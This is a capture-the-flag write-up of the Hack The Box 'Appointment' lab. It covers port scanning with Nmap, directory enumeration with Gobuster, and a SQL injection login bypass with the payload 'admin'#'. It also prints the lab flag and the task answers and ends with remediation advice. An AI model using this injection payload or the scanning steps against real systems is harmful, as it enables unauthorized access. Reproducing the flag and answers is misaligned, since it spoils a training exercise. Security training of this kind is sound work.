# Hack The Box — Appointment

## Lab Information

| Field | Details |
|---|---|
| Platform | Hack The Box — Starting Point |
| Machine | Appointment |
| Target IP | `10.129.96.240` |
| Operating system | Debian (identified by the web server banner) |
| Open port | `80/tcp` |
| Service | HTTP — Apache httpd `2.4.38` |
| Main vulnerability | SQL Injection (authentication bypass) |

## Objective

Enumerate the web server, discover the login page, and test the login functionality for SQL injection to access the application without valid credentials.

## Methodology

### 1. Port Scanning and Service Enumeration

Run an Nmap scan against all TCP ports with service-version detection:

```bash
nmap -Pn -sV -p- 10.129.96.240
```

**Result:**

```text
80/tcp open  http  Apache httpd 2.4.38 ((Debian))
```

Only TCP port `80` was found open in the scan. The web service is Apache httpd version `2.4.38` running on Debian.

![Nmap scan result](screenshots/01-nmap-scan.png)

### 2. Directory Enumeration with Gobuster

Use Gobuster in directory enumeration mode with the DirBuster lowercase wordlist:

```bash
gobuster dir \
  --url http://10.129.96.240 \
  --wordlist DirBuster-2007_directory-list-lowercase-2.3-small.txt
```

The scan found several directories that returned HTTP `301` redirects:

```text
/images/
/css/
/js/
/vendor/
/fonts/
```

These are likely static-asset directories. The screenshot does not show a discovered hidden administrative directory, so the next step is to inspect the web application itself.

![Gobuster directory enumeration](screenshots/02-gobuster-directory-enumeration.png)

### 3. Inspect the Login Page

Open the target in a browser:

```text
http://10.129.96.240/
```

The page presents a login form with a username field and a password field.

![Appointment login page](screenshots/03-login-page.png)

### 4. Test for SQL Injection

The login form is vulnerable to SQL injection. The username input shown in the successful login attempt is:

```text
admin'#
```

The `#` character is a MySQL comment marker. In a vulnerable query that places the username directly into SQL, the quote can terminate the username string and the comment marker can cause the remainder of the query (including the password condition) to be ignored.

Conceptually, an unsafe query might look like:

```sql
SELECT * FROM users
WHERE username = '<username>'
AND password = '<password>';
```

With the username input `admin'#`, the query may effectively become:

```sql
SELECT * FROM users
WHERE username = 'admin' #'
AND password = '<password>';
```

Everything after `#` on that SQL line is treated as a comment by MySQL. This can bypass the password check when the application constructs its SQL query unsafely.

The screenshot shows the username `admin'#` entered in the form and the application returning a successful login message.

![Successful login and flag](screenshots/04-login-bypass-result.png)

### 5. Retrieve the Flag

After the authentication bypass, the application displays:

```text
Congratulations!
Your flag is: e3d0796d002a446c0e622226f42e9672
```

**Flag:**

```text
e3d0796d002a446c0e622226f42e9672
```

## Task Answers

| Task | Question | Answer |
|---:|---|---|
| 1 | What does the acronym SQL stand for? | `Structured Query Language` |
| 2 | What is one of the most common types of SQL vulnerabilities? | `SQL injection` |
| 3 | Not visible in the supplied screenshots. | Not documented |
| 4 | What is the 2021 OWASP Top 10 classification for this vulnerability? | `A03:2021-Injection` |
| 5 | What service and version does Nmap report on port 80? | `Apache httpd 2.4.38 ((Debian))` |
| 6 | What is the standard port used for HTTPS? | `443` |
| 7 | What is a folder called in web-application terminology? | `directory` |
| 8 | What HTTP response code is returned for Not Found errors? | `404` |
| 9 | Which Gobuster switch specifies directory discovery rather than subdomain discovery? | `dir` |
| 10 | What single character can comment out the rest of a line in MySQL? | `#` |
| 11 | What is the first word returned by the webpage after the SQL injection login? | `Congratulations` |

![HTB task answers 1–6](screenshots/05-task-answers-1-6.png)

![HTB task answers 7–11](screenshots/06-task-answers-7-11.png)

## Key Findings

- The target exposed an HTTP service on TCP port `80`.
- Nmap identified Apache httpd `2.4.38` on Debian.
- Gobuster identified the `/images/`, `/css/`, `/js/`, `/vendor/`, and `/fonts/` directories.
- The login form was vulnerable to SQL injection.
- The username input `admin'#` bypassed the login password check.
- The application displayed the flag after successful authentication.

## What I Learned

- How to scan a target and identify its web server with Nmap.
- How to enumerate web directories using Gobuster.
- How SQL injection can occur when user input is concatenated directly into a SQL query.
- How the MySQL `#` character comments out the remainder of a line.
- Why parameterized queries should be used instead of constructing SQL queries from raw user input.

## Commands Cheat Sheet

```bash
# Scan all TCP ports and detect service versions
nmap -Pn -sV -p- 10.129.96.240

# Enumerate directories on the web server
gobuster dir \
  --url http://10.129.96.240 \
  --wordlist DirBuster-2007_directory-list-lowercase-2.3-small.txt
```

```text
# Username input used for the login bypass
admin'#
```

## Remediation

To prevent this class of SQL injection vulnerability:

- Use prepared statements and parameterized queries.
- Do not concatenate raw user input into SQL statements.
- Apply server-side input validation as an additional layer, not as a replacement for parameterized queries.
- Use a database account with only the permissions required by the application.
- Avoid exposing detailed database errors to unauthenticated users.
